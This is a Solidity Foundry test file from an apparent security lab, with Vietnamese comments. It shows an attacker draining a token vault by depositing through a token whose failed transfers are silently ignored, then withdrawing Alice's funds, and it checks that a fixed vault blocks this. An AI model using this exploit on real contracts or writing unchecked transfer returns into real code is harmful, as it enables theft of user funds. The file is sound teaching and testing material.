// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {SilentToken} from "../src/lab3-unchecked-return/SilentToken.sol";
import {TokenVault, IToken} from "../src/lab3-unchecked-return/TokenVault.sol";
import {TokenVaultFixed} from "../src/lab3-unchecked-return/TokenVaultFixed.sol";

contract Lab3UncheckedReturnTest is Test {
    SilentToken token;
    TokenVault vault;
    address alice = makeAddr("alice");
    address attacker = makeAddr("attacker");

    function setUp() public {
        token = new SilentToken();
        vault = new TokenVault(IToken(address(token)));

        // Alice co 100 token va gui het vao vault
        token.mint(alice, 100);
        vm.startPrank(alice);
        token.approve(address(vault), 100);
        vault.deposit(100);
        vm.stopPrank();
        // attacker co 0 token
    }

    function test_AttackWorksOnVulnerable() public {
        // Trang thai ban dau: attacker khong co token.
        assertEq(token.balanceOf(attacker), 0);
        assertEq(token.balanceOf(address(vault)), 100);
        assertEq(vault.deposits(attacker), 0);

        vm.startPrank(attacker);

        // Chuyen token that bai, nhung vault van ghi nhan tien gui.
        vault.deposit(100);

        assertEq(token.balanceOf(attacker), 0);
        assertEq(token.balanceOf(address(vault)), 100);
        assertEq(vault.deposits(attacker), 100);

        // Rut token that dua tren so du tien gui gia.
        vault.withdraw(100);

        vm.stopPrank();

        assertEq(token.balanceOf(attacker), 100);
        assertEq(token.balanceOf(address(vault)), 0);
        assertEq(vault.deposits(attacker), 0);

        // Alice van duoc ghi nhan co tien, nhung vault da het token.
        assertEq(vault.deposits(alice), 100);
    }

    // Buoc 2: tao src/lab3-unchecked-return/TokenVaultFixed.sol da sua loi,
    // roi viet test_AttackFailsOnFixed().

    function test_AttackFailsOnFixed() public {
        TokenVaultFixed fixedVault = new TokenVaultFixed(IToken(address(token)));

        // Alice da gui 100 token vao vault cu trong setUp().
        // Cap them 100 token de tao kich ban rieng cho vault da sua.
        token.mint(alice, 100);

        vm.startPrank(alice);
        token.approve(address(fixedVault), 100);
        fixedVault.deposit(100);
        vm.stopPrank();

        assertEq(token.balanceOf(address(fixedVault)), 100);
        assertEq(fixedVault.deposits(alice), 100);
        assertEq(token.balanceOf(attacker), 0);

        vm.startPrank(attacker);

        // Lap lai cung thao tac gui tien gia.
        vm.expectRevert(bytes("Transfer failed"));
        fixedVault.deposit(100);

        // Khong co tien gui gia nen khong the rut.
        vm.expectRevert(bytes("Not enough"));
        fixedVault.withdraw(100);

        vm.stopPrank();

        assertEq(token.balanceOf(attacker), 0);
        assertEq(fixedVault.deposits(attacker), 0);
        assertEq(token.balanceOf(address(fixedVault)), 100);
        assertEq(fixedVault.deposits(alice), 100);
    }
}
